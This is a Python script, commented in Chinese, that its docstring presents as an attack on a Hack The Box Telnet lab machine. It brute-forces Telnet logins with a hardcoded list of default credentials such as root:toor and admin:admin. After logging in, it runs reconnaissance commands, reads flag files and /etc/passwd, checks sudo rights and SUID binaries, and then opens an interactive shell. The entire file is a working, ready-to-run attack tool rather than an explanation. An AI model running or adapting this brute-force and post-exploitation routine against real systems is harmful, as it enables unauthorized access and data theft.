#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
攻击HTB Telnet - 自动暴力破解并获取Shell
"""

import socket
import time
import sys
import select

def try_login(host, port, username, password, timeout=10):
    """尝试登录"""
    try:
        # 创建socket连接
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        sock.connect((host, port))
        
        # 读取欢迎信息
        time.sleep(0.5)
        try:
            welcome = sock.recv(4096).decode('utf-8', errors='ignore')
        except:
            welcome = ""
        
        # 发送用户名
        sock.send(username.encode('ascii') + b"\n")
        time.sleep(0.5)
        
        # 读取密码提示
        try:
            prompt = sock.recv(4096).decode('utf-8', errors='ignore')
        except:
            pass
        
        # 发送密码
        sock.send(password.encode('ascii') + b"\n")
        time.sleep(2)
        
        # 读取响应
        try:
            response = sock.recv(4096).decode('utf-8', errors='ignore')
        except:
            response = ""
        
        # 检查是否登录成功
        if "incorrect" in response.lower() or "failed" in response.lower() or "denied" in response.lower():
            sock.close()
            return False, None
        
        # 可能成功，尝试执行命令验证
        sock.send(b"whoami\n")
        time.sleep(1)
        
        try:
            verify = sock.recv(4096).decode('utf-8', errors='ignore')
            if verify and len(verify) > 0:
                return True, sock
        except:
            pass
        
        sock.close()
        return False, None
        
    except Exception as e:
        return False, None

def brute_force_attack(host, port=23):
    """暴力破解攻击"""
    print("=" * 80)
    print("🔥 HTB Telnet暴力破解攻击")
    print("=" * 80)
    print()
    print(f"[*] 目标: {host}:{port}")
    print()
    
    # 扩展的凭据列表
    credentials = [
        # 常见默认凭据
        ("root", "root"),
        ("root", "toor"),
        ("root", "password"),
        ("root", "123456"),
        ("root", "admin"),
        ("root", ""),
        ("root", "root123"),
        ("root", "pass"),
        ("root", "1234"),
        ("root", "12345"),
        
        # Admin凭据
        ("admin", "admin"),
        ("admin", "password"),
        ("admin", "123456"),
        ("admin", "admin123"),
        ("admin", ""),
        
        # User凭据
        ("user", "user"),
        ("user", "password"),
        ("user", "123456"),
        ("user", ""),
        
        # Guest凭据
        ("guest", "guest"),
        ("guest", ""),
        
        # Test凭据
        ("test", "test"),
        ("test", "password"),
        
        # HTB常见凭据
        ("megatron", "megatron"),
        ("optimus", "optimus"),
        ("bumblebee", "bumblebee"),
        
        # 其他常见
        ("administrator", "administrator"),
        ("administrator", "password"),
        ("support", "support"),
        ("backup", "backup"),
    ]
    
    print(f"[*] 尝试 {len(credentials)} 组凭据...")
    print()
    
    for i, (username, password) in enumerate(credentials, 1):
        pwd_display = password if password else "(空密码)"
        print(f"[{i}/{len(credentials)}] 尝试: {username}:{pwd_display}", end="")
        
        success, sock = try_login(host, port, username, password)
        
        if success:
            print(f" ✅ 成功!")
            print()
            print("=" * 80)
            print("🎉 登录成功!")
            print("=" * 80)
            print()
            print(f"凭据: {username}:{pwd_display}")
            print()
            
            return True, sock, username, password
        else:
            print(f" ❌")
    
    print()
    print("=" * 80)
    print("❌ 暴力破解失败")
    print("=" * 80)
    print()
    print("所有凭据都失败了")
    
    return False, None, None, None

def execute_commands(sock, commands):
    """执行命令列表"""
    results = {}
    
    for cmd in commands:
        print(f"[*] 执行: {cmd}")
        sock.send(cmd.encode('ascii') + b"\n")
        time.sleep(1)
        
        try:
            output = sock.recv(8192).decode('utf-8', errors='ignore')
            results[cmd] = output
            
            # 显示输出
            if output:
                print(output)
        except:
            print("(无输出)")
        
        print()
    
    return results

def interactive_shell(sock):
    """交互式Shell"""
    print("[*] 进入交互模式...")
    print("[*] 输入命令，按Ctrl+C退出")
    print()
    
    sock.setblocking(False)
    
    try:
        while True:
            # 检查是否有数据可读
            readable, _, _ = select.select([sock, sys.stdin], [], [], 0.1)
            
            for s in readable:
                if s is sock:
                    # 从服务器接收数据
                    try:
                        data = sock.recv(4096)
                        if data:
                            print(data.decode('utf-8', errors='ignore'), end='')
                        else:
                            print("\n[*] 连接已关闭")
                            return
                    except:
                        pass
                
                elif s is sys.stdin:
                    # 从用户读取输入
                    line = sys.stdin.readline()
                    if line:
                        sock.send(line.encode('utf-8'))
    
    except KeyboardInterrupt:
        print("\n[*] 退出交互模式")
    except Exception as e:
        print(f"\n[-] 错误: {e}")

def main():
    host = "10.129.98.72"
    port = 23
    
    print()
    print("🎯 HTB靶机攻击")
    print()
    
    # 步骤1: 暴力破解
    success, sock, username, password = brute_force_attack(host, port)
    
    if not success:
        print("[-] 攻击失败")
        return
    
    # 步骤2: 获取系统信息
    print("=" * 80)
    print("📊 收集系统信息")
    print("=" * 80)
    print()
    
    recon_commands = [
        "whoami",
        "id",
        "uname -a",
        "cat /etc/os-release",
        "hostname",
        "ip a",
        "pwd",
        "ls -la",
    ]
    
    recon_results = execute_commands(sock, recon_commands)
    
    # 步骤3: 查找flag
    print("=" * 80)
    print("🚩 查找Flag")
    print("=" * 80)
    print()
    
    flag_commands = [
        "find / -name 'user.txt' 2>/dev/null",
        "find / -name 'root.txt' 2>/dev/null",
        "find / -name '*.txt' -path '/home/*' 2>/dev/null",
        "ls -la /home/",
        "ls -la /root/",
    ]
    
    flag_results = execute_commands(sock, flag_commands)
    
    # 步骤4: 尝试读取flag
    print("=" * 80)
    print("📖 尝试读取Flag")
    print("=" * 80)
    print()
    
    read_commands = [
        "cat /home/*/user.txt",
        "cat /root/root.txt",
        "cat /home/user.txt",
        "cat /root.txt",
    ]
    
    read_results = execute_commands(sock, read_commands)
    
    # 步骤5: 权限提升检查
    print("=" * 80)
    print("🔓 权限提升检查")
    print("=" * 80)
    print()
    
    privesc_commands = [
        "sudo -l",
        "find / -perm -4000 2>/dev/null | head -20",
        "cat /etc/passwd",
    ]
    
    privesc_results = execute_commands(sock, privesc_commands)
    
    # 步骤6: 进入交互模式
    print("=" * 80)
    print("🎮 进入交互模式")
    print("=" * 80)
    print()
    
    interactive_shell(sock)
    
    sock.close()
    print()
    print("[*] 连接已关闭")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n[*] 用户中断")
    except Exception as e:
        print(f"\n[-] 错误: {e}")
        import traceback
        traceback.print_exc()
